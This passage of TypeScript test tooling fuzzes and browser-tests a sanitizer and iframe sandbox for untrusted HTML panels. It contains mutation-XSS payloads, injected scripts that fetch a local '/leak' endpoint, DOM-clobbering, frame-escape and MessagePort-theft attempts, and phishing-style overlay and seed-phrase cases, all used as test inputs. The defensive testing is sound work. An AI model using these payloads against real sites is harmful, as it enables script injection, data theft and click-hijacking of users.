 "<svg>","</svg>","<math>","</math>","<mtext>","<mglyph>","<annotation-xml encoding=text/html>","<foreignObject>","<desc>","<title>","</title>","<style>","</style>","<script>","</script>","<noscript>","</noscript>","<template>","</template>","<table>","<tr>","<td>","</table>","<select>","<option>","</select>","<form>","</form>","<a href=x>","</a>","<img src=x onerror=x>","<iframe>","</iframe>","<noembed>","<noframes>","<xmp>","</xmp>","<plaintext>","<listing>","<base href=x>","<!--","-->","--!>","<![CDATA[","]]>","<?x?>","<!x>","</","<","<a","&lt;","&gt;","&amp;","&#60;","&#x3c;","&","\n","\n\n"," ","x","\"","'","=","/",">","title=\"</style><img>\"","class=\"a\"","data-bind=\"x\"","value=\"<script>\"","placeholder=\"</textarea>\"","<div class=\"</div><img src=x>\">","<input value=\"--><img>\">","<br/>","<p/>","\u0000","\r","\f"," "];
let seed = Number(process.argv[2] ?? 1); const rnd = (n: number) => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed % n; };
const known = [`<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">`,`<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">`,`<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`,`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,`<textarea></textarea><script>alert(1)</script>`,`<pre>\n\n<b>x</b></pre>`,`<listing>\n\nx</listing>`,`<!--><img src=x>-->`,`<![CDATA[<img src=x>]]>`,`<svg><![CDATA[<img src=x>]]></svg>`,`<svg><style><img src=x onerror=alert(1)></style></svg>`,`<math><annotation-xml encoding="text/html"><style><img src=x></style></annotation-xml></math>`,`<select><style></select><img src=x></style>`,`<table><style></table><img src=x></style>`,`<title><img src=x></title>`,`<xmp><img src=x></xmp>`,`<div><p></div><p>`,`<p><div>x</div></p>`,`<button><button>x</button></button>`,`<details><summary><details>`,`<h1><h2>x</h2></h1>`,`<li><li>`,`<textarea>&lt;/textarea&gt;&lt;img src=x&gt;</textarea>`,`<div title="&quot;&gt;&lt;img src=x&gt;">`,`<input value="&quot;&gt;&lt;img src=x&gt;">`];
const stats: any = { strict: { tried: 0, accepted: 0, unstable: 0, notAllowed: 0, refusedBySelfCheck: 0 }, loose: { tried: 0, accepted: 0, unstable: 0, notAllowed: 0, refusedBySelfCheck: 0 } };
const accepted: string[] = []; const fails: string[] = []; const N = Number(process.argv[3] ?? 200000);
const BAD = /<(script|svg|math|style(?!>[^<]*<\/style>)|img|iframe|a[ >]|form|table|select|template|noscript|meta|base|link|object|embed|plaintext|xmp|title|noembed|noframes)/i;
const one = (s: string, mode: "strict" | "loose") => {
  const st = stats[mode]; st.tried++; const r = checkPanel(s, { strictParse: mode === "strict" });
  if (!r.ok) { if (r.reasons[0]?.includes("re-parses")) { st.refusedBySelfCheck++; if (fails.length < 20) fails.push("selfcheck:" + JSON.stringify(s)); } return; }
  st.accepted++; const r2 = checkPanel(r.canonical!, { strictParse: false });
  if (!r2.ok || r2.canonical !== r.canonical) { st.unstable++; if (fails.length < 20) fails.push("unstable:" + JSON.stringify(s) + " => " + JSON.stringify(r.canonical)); }
  const tree = JSON.stringify(treeOf(parseBody(r.canonical!)));
  if (/"n":"(script|svg|math|img|iframe|a|form|table|select|template|noscript|meta|base|link|object|embed|plaintext|xmp|title|noembed|noframes)"/.test(tree)) { st.notAllowed++; if (fails.length < 20) fails.push("notAllowed:" + JSON.stringify(s)); }
  if (accepted.length < 3000 && rnd(4) === 0) accepted.push(r.canonical!);
};
for (const s of known) { one(s, "strict"); one(s, "loose"); }
for (let i = 0; i < N; i++) { let s = ""; const len = 1 + rnd(14); for (let j = 0; j < len; j++) s += bits[rnd(bits.length)]; one(s, "strict"); one(s, "loose"); }
const knownResults = known.map((s) => { const r = checkPanel(s); return { s, ok: r.ok, why: r.reasons[0] }; });
await Bun.write(import.meta.dir + "/out/fuzz.json", JSON.stringify({ stats, fails, knownResults, accepted: [...new Set(accepted)] }, null, 1));
console.log(JSON.stringify({ stats, fails: fails.slice(0, 8), knownAccepted: knownResults.filter((k) => k.ok).map((k) => k.s), sample: [...new Set(accepted)].length }, null, 1));
```

### driver.ts: Chrome and Firefox with real input

```ts
// Two small real-input browser drivers, no download: Chrome over CDP, Firefox over WebDriver BiDi.
import { mkdirSync, readFileSync, existsSync } from "fs";
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
class Ws {
  ws!: WebSocket; id = 0; wait = new Map<number, any>();
  async open(url: string) { this.ws = new WebSocket(url); await new Promise((res, rej) => { this.ws.onopen = res; this.ws.onerror = rej; }); this.ws.onmessage = (e) => { const m = JSON.parse(String(e.data)); if (m.id && this.wait.has(m.id)) { const w = this.wait.get(m.id); this.wait.delete(m.id); (m.error ? w.rej(new Error(JSON.stringify(m.error) + (m.message || ""))) : w.res(m.result)); } }; }
  call(obj: any) { const id = ++this.id; return new Promise<any>((res, rej) => { this.wait.set(id, { res, rej }); this.ws.send(JSON.stringify({ id, ...obj })); setTimeout(() => { if (this.wait.has(id)) { this.wait.delete(id); rej(new Error("timeout " + JSON.stringify(obj).slice(0, 120))); } }, 45000); }); }
}
export interface Driver { name: string; version: string; goto(u: string): Promise<void>; eval(e: string): Promise<any>; click(x: number, y: number, n?: number, gap?: number): Promise<void>; type(t: string): Promise<void>; press(k: "Tab" | "Enter"): Promise<void>; close(): Promise<void>; netlog: string; reset(): Promise<void>; }
export async function chrome(dir: string, logNet = true): Promise<Driver> {
  mkdirSync(dir, { recursive: true }); const net = dir + "/netlog.json";
  const p = Bun.spawn(["/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "--headless=new", "--remote-debugging-port=0", `--user-data-dir=${dir}/profile`, "--no-first-run", "--no-default-browser-check", "--disable-background-networking", "--window-size=1000,700", ...(logNet ? [`--log-net-log=${net}`] : []), "about:blank"], { stdout: "ignore", stderr: "ignore" });
  const portFile = `${dir}/profile/DevToolsActivePort`; for (let i = 0; i < 1200 && !existsSync(portFile); i++) await sleep(100);
  const [port, path] = readFileSync(portFile, "utf8").split("\n"); const w = new Ws(); await w.open(`ws://127.0.0.1:${port}${path}`);
  const { targetId } = await w.call({ method: "Target.createTarget", params: { url: "about:blank" } }); const { sessionId } = await w.call({ method: "Target.attachToTarget", params: { targetId, flatten: true } });
  const s = (method: string, params: any = {}) => w.call({ method, params, sessionId });
  await s("Page.enable"); await s("Runtime.enable"); await s("Page.bringToFront");
  await w.call({ method: "Browser.setDownloadBehavior", params: { behavior: "allow", downloadPath: dir + "/dl" } });
  const version = (await w.call({ method: "Browser.getVersion" })).product;
  const mouse = (type: string, x: number, y: number, clickCount = 1) => s("Input.dispatchMouseEvent", { type, x, y, button: type === "mouseMoved" ? "none" : "left", clickCount });
  return { name: "chrome", version, netlog: net,
    reset: async () => { const { targetInfos } = await w.call({ method: "Target.getTargets" }); for (const t of targetInfos) if (t.type === "page" && t.targetId !== targetId) await w.call({ method: "Target.closeTarget", params: { targetId: t.targetId } }); await s("Page.bringToFront"); },
    goto: async (u) => { await s("Page.navigate", { url: u }); },
    eval: async (e) => { const r = await s("Runtime.evaluate", { expression: `(async()=>JSON.stringify(await (${e})))()`, awaitPromise: true, returnByValue: true }); if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description || r.exceptionDetails.text); return r.result.value === undefined ? undefined : JSON.parse(r.result.value); },
    click: async (x, y, n = 1, gap = 0) => { await mouse("mouseMoved", x, y); for (let i = 1; i <= n; i++) { await mouse("mousePressed", x, y, i); await mouse("mouseReleased", x, y, i); if (gap && i < n) await sleep(gap); } },
    type: async (t) => { for (const c of t) { await s("Input.dispatchKeyEvent", { type: "keyDown", text: c, key: c }); await s("Input.dispatchKeyEvent", { type: "keyUp", key: c }); } },
    press: async (k) => { const code = k === "Tab" ? 9 : 13; const text = k === "Enter" ? "\r" : undefined; await s("Input.dispatchKeyEvent", { type: "rawKeyDown", key: k, code: k, windowsVirtualKeyCode: code, text }); await s("Input.dispatchKeyEvent", { type: "keyUp", key: k, code: k, windowsVirtualKeyCode: code }); },
    close: async () => { try { await w.call({ method: "Browser.close" }); } catch {} await Promise.race([p.exited, sleep(5000)]); p.kill(); await sleep(300); },
  };
}
export async function firefox(dir: string, logNet = true): Promise<Driver> {
  mkdirSync(dir + "/profile", { recursive: true }); mkdirSync(dir + "/dl", { recursive: true }); const net = dir + "/dns.log";
  await Bun.write(dir + "/profile/user.js", [`user_pref("browser.shell.checkDefaultBrowser",false);`, `user_pref("datareporting.policy.dataSubmissionEnabled",false);`, `user_pref("browser.download.folderList",2);`, `user_pref("browser.download.dir","${dir}/dl");`, `user_pref("browser.download.useDownloadDir",true);`, `user_pref("browser.aboutwelcome.enabled",false);`, `user_pref("network.dns.disablePrefetch",false);`, `user_pref("network.dns.disablePrefetchFromHTTPS",false);`, `user_pref("network.predictor.enabled",true);`, `user_pref("focusmanager.testmode",true);`].join("\n"));
  const port = 9400 + Math.floor(Math.random() * 400);
  const p = Bun.spawn(["/Applications/Firefox Developer Edition.app/Contents/MacOS/firefox", "--headless", "--no-remote", "--profile", dir + "/profile", `--remote-debugging-port=${port}`, "--width=1000", "--height=700", "about:blank"], { stdout: "ignore", stderr: Bun.file(dir + "/stderr.log"), env: { ...process.env, ...(logNet ? { MOZ_LOG: "nsHostResolver:5", MOZ_LOG_FILE: net } : {}), MOZ_REMOTE_SETTINGS_DEVTOOLS: "1" } });
  const w = new Ws(); for (let i = 0; ; i++) { try { await w.open(`ws://127.0.0.1:${port}/session`); break; } catch (e) { if (i > 480) throw e; await sleep(250); } }
  const sess = await w.call({ method: "session.new", params: { capabilities: {} } });
  const b = (method: string, params: any) => w.call({ method, params });
  const tree = await b("browsingContext.getTree", {}); const ctx = tree.contexts[0].context;
  const act = (actions: any[]) => b("input.performActions", { context: ctx, actions });
  return { name: "firefox", version: `${sess.capabilities.browserName} ${sess.capabilities.browserVersion}`, netlog: net,
    reset: async () => { const t = await b("browsingContext.getTree", {}); for (const c of t.contexts) if (c.context !== ctx) await b("browsingContext.close", { context: c.context }); await b("browsingContext.activate", { context: ctx }); },
    goto: async (u) => { await b("browsingContext.navigate", { context: ctx, url: u, wait: "none" }); },
    eval: async (e) => { const r = await b("script.evaluate", { expression: `(async()=>JSON.stringify(await (${e})))()`, target: { context: ctx }, awaitPromise: true, resultOwnership: "none" }); if (r.type === "exception") throw new Error(r.exceptionDetails.text); return r.result.value === undefined ? undefined : JSON.parse(r.result.value); },
    click: async (x, y, n = 1, gap = 0) => { const seq: any[] = [{ type: "pointerMove", x: Math.round(x), y: Math.round(y) }]; if (process.env.FRAMECTX) { const t = await b("browsingContext.getTree", { root: ctx }); const kid = t.contexts[0].children?.[0]?.context; if (kid) { for (let i = 0; i < n; i++) seq.push({ type: "pointerDown", button: 0 }, { type: "pointerUp", button: 0 }); await b("input.performActions", { context: kid, actions: [{ type: "pointer", id: "m", parameters: { pointerType: "mouse" }, actions: seq }] }); return; } } for (let i = 0; i < n; i++) { seq.push({ type: "pointerDown", button: 0 }, { type: "pointerUp", button: 0 }); if (gap && i < n - 1) seq.push({ type: "pause", duration: gap }); } await act([{ type: "pointer", id: "m", parameters: { pointerType: "mouse" }, actions: seq }]); },
    type: async (t) => { const seq: any[] = []; for (const c of t) seq.push({ type: "keyDown", value: c }, { type: "keyUp", value: c }); await act([{ type: "key", id: "k", actions: seq }]); },
    press: async (k) => { const v = k === "Tab" ? "" : ""; await act([{ type: "key", id: "k", actions: [{ type: "keyDown", value: v }, { type: "keyUp", value: v }] }]); },
    close: async () => { try { await w.call({ method: "browser.close", params: {} }); } catch {} await Promise.race([p.exited, sleep(5000)]); p.kill(); await sleep(300); },
  };
}
```

### run.ts: the runner

```ts
import { createHash } from "crypto";
import { readFileSync, appendFileSync } from "fs";
import { chrome, firefox, type Driver } from "./driver";
import { CASES, GOOD, type Ctx } from "./cases";
import { checkPanel, checkLogic, parseBody, treeOf, LIMITS } from "./check";
import { MODS } from "./wasm";
const dir = import.meta.dir, out = dir + "/out"; const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const only = process.argv[2]?.split(",") ?? ["chrome", "firefox"]; const part = process.argv[3] ?? "all";
const log = (s: string) => { console.log(s); appendFileSync(out + "/progress.log", s + "\n"); };
const panels: Record<string, string> = {}; const hits: Record<string, string[]> = {}; let tcp = 0;
const rem = Bun.serve({ port: 0, hostname: "127.0.0.1", fetch(req) { const u = new URL(req.url), run = (u.searchParams.get("run") ?? "?").replaceAll(" ", "+");
  if (u.pathname.startsWith("/panel/")) { const hard = readFileSync(dir + "/web/hard.js", "utf8"); const hash = "sha256-" + createHash("sha256").update(hard).digest("base64"); return new Response(`<!doctype html><meta charset=utf-8><script>${hard}</script>` + (panels[decodeURIComponent(u.pathname.slice(7))] ?? "<p>other panel</p>"), { headers: { "content-type": "text/html", "content-security-policy": `default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'; script-src '${hash}'` } }); }
  if (u.pathname === "/panel") { const hard = readFileSync(dir + "/web/hard.js", "utf8"); const hash = "sha256-" + createHash("sha256").update(hard).digest("base64"); return new Response(`<!doctype html><meta charset=utf-8><script>${hard}</script>` + panels[u.searchParams.get("id")!], { headers: { "content-type": "text/html", "content-security-policy": `default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'; script-src '${hash}'` } }); }
  if (u.pathname.startsWith("/leak")) { (hits[run] ??= []).push("request"); return new Response("", { headers: { "access-control-allow-origin": "*" } }); }
  if (u.pathname.startsWith("/escape")) { (hits[run] ??= []).push("navigated"); return new Response(`<!doctype html><script>parent.postMessage({ran:"remote-page"},"*");fetch("/leak?run=${run}&from=page",{mode:"no-cors"})</script>`, { headers: { "content-type": "text/html" } }); }
  return new Response(""); } });
const raw = Bun.listen({ hostname: "127.0.0.1", port: 0, socket: { open() { tcp++; }, data() {}, close() {} } });
const app = Bun.serve({ port: 0, hostname: "127.0.0.1", async fetch(req) { const u = new URL(req.url), p = u.pathname;
  if (p === "/app") return new Response(`<!doctype html><meta charset=utf-8><title>agentix-app</title><body style="margin:0"><script src="/app.js"></script>`, { headers: { "content-type": "text/html", ...(u.searchParams.get("guard") === "0" ? {} : u.searchParams.get("guard") === "x" ? { "content-security-policy": `frame-src ${REMX}/panel/` } : { "content-security-policy": "frame-src 'none'" }) } });
  if (p === "/hash") return new Response("sha256-" + createHash("sha256").update(await Bun.file(dir + "/web/" + u.searchParams.get("f")).text()).digest("base64"));
  if (p === "/favicon.ico") return new Response("");
  const f = Bun.file(dir + "/web" + p); if (await f.exists()) return new Response(f, { headers: { "content-type": "text/javascript" } }); return new Response("", { status: 404 }); } });
const REMX = `http://localhost:${rem.port}`; const REM = `http://127.0.0.1:${rem.port}`, APP = `http://127.0.0.1:${app.port}`;
const ctxFor = (run: string): Ctx => ({ L: (t = "") => `${REM}/leak?run=${run}&t=${t}`, E: () => `${REM}/escape?run=${run}`, J: () => `parent.postMessage({ran:'script'},'*');fetch('${REM}/leak?run=${run}&t=js',{mode:'no-cors'})`, dns: `u0-${createHash("sha1").update(run).digest("hex").slice(0, 16)}.example.com`, tcp: `http://localhost:${raw.port}/` });
async function open(d: Driver, run: string, guard = 1) { await d.goto(`${APP}/app?guard=${guard}&run=${encodeURIComponent(run)}`); for (let i = 0; i < 200; i++) { try { if (await d.eval(`location.search.includes(${JSON.stringify(encodeURIComponent(run))}) && window.ready === true`)) return; } catch {} await sleep(25); } throw new Error("app not ready " + run); }
const J = JSON.stringify;
const mount = (d: Driver, o: any) => d.eval(`mount(${J(o)}).then(()=>1)`);
async function results(d: Driver) { for (let i = 0; i < 20; i++) { try { const has = await d.eval(`typeof window.results === "function"`); if (has) return await d.eval(`results()`); return { moved: await d.eval(`location.href`) }; } catch { await sleep(50); } } return { moved: "unreadable" }; }
async function one(d: Driver, c: any, rm: string[]) {
  const label = rm.length ? rm.join("+") : "guarded"; const run = `${d.name}.${c.id}.${label}`; const ctx = ctxFor(run); const t0 = tcp; const plain = rm.includes("plain");
  await open(d, run, rm.includes("frame-src") || plain ? 0 : 1);
  await mount(d, { html: c.html(ctx), rm: rm.filter((x) => x !== "frame-src" && x !== "plain"), plain });
  await sleep(200); if (c.click) await d.click(300, 200); await sleep(c.ev ? 2000 : 1200);
  const r: any = await results(d); if (rm.includes("sb-popups")) await d.reset();
  return { run, label, hits: hits[run] ?? [], ran: r.ran ?? [], loads: r.loads, moved: r.moved && !String(r.moved).includes("/app?") ? r.moved : null, tcp: tcp - t0, dns: ctx.dns };
}
const fired = (x: any) => x.hits.length > 0 || x.ran.length > 0 || !!x.moved || x.tcp > 0;
const R: any = { meta: {}, generic: {}, custom: {}, check: {}, parity: {} };
const save = () => Bun.write(`${out}/results-${only.join("-")}-${part}${process.env.CASES || process.env.MULTI ? "-subset" : ""}.json`, J(R, null, 1));

/* The check, browser-free. */
function checkRows() {
  const c = ctxFor("check"); const verdicts: any = {};
  for (const k of CASES) { const r = checkPanel(k.html(c)); verdicts[k.id] = r.ok ? "PASSED CHECK" : r.reasons[0]; }
  const extra: Record<string, string> = {
    "position:fixed": `<style>.a{position:fixed}</style>`, "position:sticky": `<style>.a{position:sticky}</style>`, "::before content": `<style>.a::before{content:"9"}</style>`, "content prop": `<style>.a{content:"9"}</style>`, "@media": `<style>@media (min-width:1px){.a{color:red}}</style>`, "@keyframes": `<style>@keyframes k{to{top:0}}</style>`, "@namespace": `<style>@namespace x url(y);</style>`, "@supports": `<style>@supports (top:0){.a{top:0}}</style>`, "@layer": `<style>@layer a{.a{top:0}}</style>`, "@container": `<style>@container (min-width:1px){.a{top:0}}</style>`, "nested rule": `<style>.a{.b{top:0}}</style>`,
    ":has": `<style>div:has(a){top:0}</style>`, ":not": `<style>div:not(.a){top:0}</style>`, ":visited": `<style>div:visited{top:0}</style>`, "[value]": `<style>input[value="a"]{top:0}</style>`, "::after": `<style>.a::after{top:0}</style>`, "::selection": `<style>.a::selection{color:red}</style>`, "universal *": `<style>*{top:0}</style>`,
    "animation": `<style>.a{animation:k 1s}</style>`, "transition": `<style>.a{transition:all 1s}</style>`, "filter": `<style>.a{filter:blur(40px)}</style>`, "backdrop-filter": `<style>.a{backdrop-filter:blur(40px)}</style>`, "mask": `<style>.a{mask:none}</style>`, "direction": `<style>.a{direction:rtl}</style>`, "unicode-bidi": `<style>.a{unicode-bidi:bidi-override}</style>`, "user-select": `<style>.a{user-select:all}</style>`, "cursor": `<style>.a{cursor:none}</style>`, "custom font-family": `<style>.a{font-family:Evil}</style>`, "custom property": `<style>.a{--agx-x:1}</style>`, "foreign var": `<style>.a{color:var(--x)}</style>`, "big shadow": `<style>.a{box-shadow:0 0 200px 100px red}</style>`, "calc bomb": `<style>.a{width:calc(calc(calc(calc(calc(1px)))))}</style>`, "css escape": `<style>.a{color:\\72 ed}</style>`,
    "bidi char": `<div>‮123</div>`, "type=password": `<input type="password">`, "type=email": `<input type="email">`, "type=file": `<input type="file">`, "type=hidden": `<input type="hidden">`, "type=image": `<input type="image">`, "name": `<input name="seed">`, "id": `<div id="a"></div>`, "autofocus": `<input autofocus>`, "contenteditable": `<div contenteditable></div>`, "draggable": `<div draggable="true"></div>`, "popover": `<div popover></div>`, "dir": `<div dir="rtl"></div>`, "target": `<div target="_top"></div>`, "autocomplete=on": `<input autocomplete="on">`, "data-bind=constructor": `<i data-bind="constructor"></i>`.replaceAll("i", "b").replace("<b data-bbnd", "<span data-bind").replace("</b>", "</span>"), "bind constructor": `<span data-bind="constructor"></span>`, "bind __proto__": `<span data-bind="__proto__"></span>`, "ask other": `<button data-ask="transfer"></button>`, "two styles": `<style>.a{top:0}</style><style>.b{top:0}</style>`, "comment": `<!-- x --><div></div>`, "huge html": "<div></div>".repeat(40000), "too many nodes": "<br>".repeat(6000), "too deep": "<div>".repeat(80) + "</div>".repeat(80), "huge css": `<style>${".a{top:0}".repeat(9000)}</style>`,
  };
  const ex: any = {}; for (const [k, h] of Object.entries(extra)) { const r = checkPanel(h); ex[k] = r.ok ? "PASSED CHECK" : r.reasons[0]; }
  const residual: any = {}; for (const [k, h] of Object.entries({ "font-size:0": `<style>.a{font-size:0}</style>`, "color:transparent": `<style>.a{color:transparent}</style>`, "fake approval lookalike": `<style>.a{position:absolute;top:0;left:0;width:100%;height:100%}</style><div class="a"><button>Approve</button></div>`, "seed phrase box": `<label>Enter seed phrase<input type="text"></label>`, ":hover moves a button": `<style>.a:hover{transform:translateX(90px)}</style><button class="a">x</button>` })) residual[k] = checkPanel(h).ok ? "passes (expected: stopped by design, not by the check)" : "refused";
  const logic: any = {}; for (const [k, m] of Object.entries(MODS)) logic[k] = checkLogic(m);
  R.check = { verdicts, extra: ex, residual, logic, good: checkPanel(GOOD.book) };
  const missed = [...Object.entries(verdicts), ...Object.entries(ex)].filter(([, v]) => v === "PASSED CHECK").map(([k]) => k);
  log(`check: ${Object.keys(verdicts).length + Object.keys(ex).length} hostile inputs, passed through: ${J(missed)}; good panel ok=${R.check.good.ok} ${J(R.check.good.reasons)}`);
}

async function generic(d: Driver) {
  const res: any = (R.generic[d.name] = {});
  for (const c of CASES.filter((k) => (!process.env.CASES || process.env.CASES.split(",").includes(k.id)) && (!process.env.MULTI || k.d.length > 1))) {
    const modes: string[][] = [[], c.d]; if (c.d.length > 1) for (const x of c.d) modes.push([x]);
    const rows: any[] = [];
    for (const m of modes) { try { rows.push(await one(d, c, m)); } catch { try { await sleep(500); rows.push(await one(d, c, m)); } catch (e: any) { const lb = m.join("+") || "guarded"; const h = hits[`${d.name}.${c.id}.${lb}`] ?? []; rows.push({ label: lb, error: h.length ? undefined : String(e.message).slice(0, 200), hits: h, ran: [], note: "page moved during the run" }); } } }
    res[c.id] = { row: c.row, ev: c.ev, rows }; const g = rows[0], all = rows[1];
    log(`${d.name} ${c.id}: guarded=${g.error ? "ERR" : fired(g) ? "FIRED!" : "held"} loads=${g.loads} | removed ${c.d.join("+")}=${all.error ? "ERR " + all.error : fired(all) ? "fired" : "no-fire"}${rows.slice(2).map((r) => ` | only ${r.label}=${r.error ? "ERR" : fired(r) ? "fired" : "held"}`).join("")}`);
    await save();
  }
}

const b64 = (u: Uint8Array) => Buffer.from(u).toString("base64");
const GO = `<style>.go{position:absolute;left:0;top:0;width:100%;height:100%;display:block}</style>`;
async function custom(d: Driver) {
  const C: any = (R.custom[d.name] = {}); const run = (n: string) => `${d.name}.${n}.${Math.random().toString(36).slice(2, 7)}`;
  const step = async (name: string, fn: () => Promise<any>) => { try { C[name] = await fn(); } catch (e: any) { C[name] = { error: String(e.message).slice(0, 300) }; } log(`${d.name} ${name}: ${J(C[name]).slice(0, 400)}`); await save(); };
  await step("good-panel", async () => {
    const chk = checkPanel(GOOD.book); await open(d, run("good")); await mount(d, { html: chk.canonical }); await sleep(150);
    await d.eval(`send({type:"data",values:{symbol:"ETH",total:"12",side:"up",stale:false,bids:[{px:"1"},{px:"2"}]}})`); await sleep(100);
    const first = await d.eval(`peek("[data-bind=total],[data-bind=px]")`); const st1 = await d.eval(`peek("[data-state=up] strong")`);
    await d.eval(`send({type:"data",values:{side:"down"}})`); await sleep(60); const st2 = await d.eval(`peek("[data-state=down] strong")`);
    await d.eval(`send({type:"data",values:{bids:Array.from({length:5000},(_, i)=>({px:String(i)}))}})`); await sleep(300); const rows = await d.eval(`peek("ul[data-clipped=\\"5000\\"] li").then(r=>r&&r.length)`);
    const r: any = await results(d); return { checkOk: chk.ok, values: first, stateUp: st1, stateDown: st2, clippedRows: rows, loads: r.loads, leaks: 0 };
  });
  await step("good-click-type", async () => {
    await open(d, run("gc")); const c1 = checkPanel(`${GO}<button class="go" data-on-click="buy">x</button>`); await mount(d, { html: c1.canonical }); await sleep(200); await d.click(300, 200); await sleep(150); const clicks: any = await results(d);
    await open(d, run("gi")); const c2 = checkPanel(`${GO}<input class="go" type="text" data-on-input="size">`); await mount(d, { html: c2.canonical }); await sleep(200); await d.click(300, 200); await sleep(80); await d.type("12"); await sleep(150); const inp: any = await results(d);
    return { click: clicks.msgs.filter((m: any) => m.type === "event"), input: inp.msgs.filter((m: any) => m.type === "event") };
  });
  await step("clobber", async () => {
    const P = `<style>.go{position:absolute;left:0;top:0;width:100%;height:100%;display:block}</style><img name="querySelectorAll"><img name="getElementById"><form class="go" data-on-click="buy"><input name="closest"><input name="getAttribute"><input name="click"></form><span data-bind="total">-</span>`; const out: any = {};
    for (const naive of [true, false]) { await open(d, run("cl")); await mount(d, { html: P, naive }); await sleep(150); await d.eval(`send({type:"data",values:{total:"ok"}})`); await sleep(80); await d.click(300, 200); await sleep(150); const pk = await d.eval(`peek("[data-bind=total]")`); const r: any = await results(d); out[naive ? "plain" : "hardened"] = { filled: pk, event: r.msgs.filter((m: any) => m.type === "event").length }; }
    return out;
  });
  await step("inherited-keys", async () => { const P = `<span data-bind="constructor">-</span><span data-bind="toString">-</span><span data-bind="total">-</span>`; const out: any = {}; for (const naive of [true, false]) { await open(d, run("pk")); await mount(d, { html: P, naive }); await sleep(120); await d.eval(`send({type:"data",values:{total:"ok"}})`); await sleep(80); out[naive ? "plain" : "hardened"] = await d.eval(`peek("span")`); } return out; });
  await step("fake-click", async () => { const P = `${GO}<button class="go" data-on-click="buy">x</button><script>setTimeout(()=>document.querySelector(".go").click(),400)</script>`; const out: any = {}; for (const naive of [true, false]) { await open(d, run("ft")); await mount(d, { html: P, naive, rm: ["script"] }); await sleep(800); const r: any = await results(d); out[naive ? "plain" : "hardened"] = r.msgs.filter((m: any) => m.type === "event").length; } return out; });
  await step("second-port", async () => { const out: any = {}; for (const naive of [true, false]) { await open(d, run("sp")); await mount(d, { html: `<span data-bind="total">-</span>`, naive }); await sleep(120); const got = await d.eval(`(async()=>{const ch=new MessageChannel();const seen=[];ch.port1.onmessage=m=>seen.push(m.data);state.frames[0].f.contentWindow.postMessage("x","*",[ch.port2]);await new Promise(r=>setTimeout(r,150));return seen.length})()`); out[naive ? "plain" : "hardened"] = got; } return out; });
  await step("sibling-port", async () => {
    const atk = `<script>const ch=new MessageChannel();ch.port1.onmessage=(m)=>parent.postMessage({ran:"got-victim-port"},"*");setTimeout(()=>{for(let i=0;i<parent.frames.length;i++){if(parent.frames[i]!==window)parent.frames[i].postMessage("x","*",[ch.port2]);}},50)</script>`; const out: any = {};
    for (const naive of [true, false]) { await open(d, run("sib")); await mount(d, { html: `<span>v</span>`, naive, noPort: true, x: 0, y: 0, w: 200, h: 100 }); await mount(d, { html: atk, naive: false, rm: ["script"], x: 0, y: 200, w: 200, h: 100 }); await sleep(350); const r: any = await results(d); out[naive ? "plain" : "hardened"] = r.ran; }
    return out;
  });
  await step("read-sibling", async () => { const atk = `<script>setTimeout(()=>{try{parent.postMessage({read:"sibling:"+parent.frames[0].document.body.innerText},"*")}catch(e){parent.postMessage({ran:"denied"},"*")}},60)</script>`; const out: any = {}; for (const rm of [["script"], ["script", "sb-origin"]]) { await open(d, run("rs")); await mount(d, { html: `<span>secret</span>`, rm: rm.includes("sb-origin") ? ["sb-origin"] : [], w: 200, h: 100 }); await mount(d, { html: atk, rm, y: 200, w: 200, h: 100 }); await sleep(320); out[rm.join("+")] = ((await results(d)) as any).ran; } return out; });
  await step("window-message-ignored", async () => { await open(d, run("wm")); await mount(d, { html: `<script>parent.postMessage({type:"ask",ask:"trade",trusted:true},"*")</script>`, rm: ["script"] }); await d.eval(`gate()`); await sleep(200); return { opened: await d.eval(`state.opened`) }; });
  await step("bound-value", async () => { const V = `<img src=x onerror=parent.postMessage({ran:'bound'},'*')>`; await open(d, run("bv")); await mount(d, { html: `<span data-bind="p">-</span>` }); await sleep(100); await d.eval(`send({type:"data",values:{p:${J(V)}}})`); await sleep(120); const shown = await d.eval(`peek("span")`); const ran = ((await results(d)) as any).ran; await open(d, run("bvc")); await mount(d, { html: `<span id="s">-</span><script>setTimeout(()=>{document.getElementById("s").innerHTML=${J(V)}},40)</script>`, rm: ["script"] }); await sleep(600); return { guarded: { shown, ran }, control_innerHTML_with_script_allowed: ((await results(d)) as any).ran }; });
  await step("second-load-signal", async () => { const out: any = {}; for (const [n, html, click] of [["benign", `<span>x</span>`, false], ["meta-refresh", `<meta http-equiv="refresh" content="0;url=${REM}/escape?run=${d.name}.sl">`, false], ["link-click", `${GO}<a class="go" href="${REM}/escape?run=${d.name}.sl2">x</a>`, true]] as const) { await open(d, run("sl")); await mount(d, { html }); await sleep(150); if (click) await d.click(300, 200); await sleep(700); out[n] = ((await results(d)) as any).loads; } return out; });
  await step("slot-overflow", async () => {
    const big = `<style>.b{position:absolute;left:-5000px;top:-5000px;width:99999px;height:99999px;background:red}</style><div class="b" data-on-click="stolen"></div>`;
    await open(d, run("so")); await mount(d, { html: big }); await sleep(150); await d.click(775, 50); await sleep(100); const g: any = await results(d); const rect = await d.eval(`(()=>{const r=state.frames[0].f.getBoundingClientRect();return [r.left,r.top,r.width,r.height]})()`);
    await open(d, run("soc")); await d.eval(`(()=>{const s=document.createElement("div");s.innerHTML=${J(big.replace("absolute", "fixed"))};document.body.append(s);s.querySelector(".b").style.zIndex=99;return 1})()`); await sleep(100); await d.click(775, 50); await sleep(100); const c: any = await results(d);
    return { framed: { appClicks: g.appClicks, stolen: g.msgs.filter((m: any) => m.name === "stolen").length, frameRect: rect }, control_no_frame: { appClicks: c.appClicks } };
  });
  const askPanel = `${GO}<button class="go" data-ask="trade" data-side="buy">Buy</button>`;
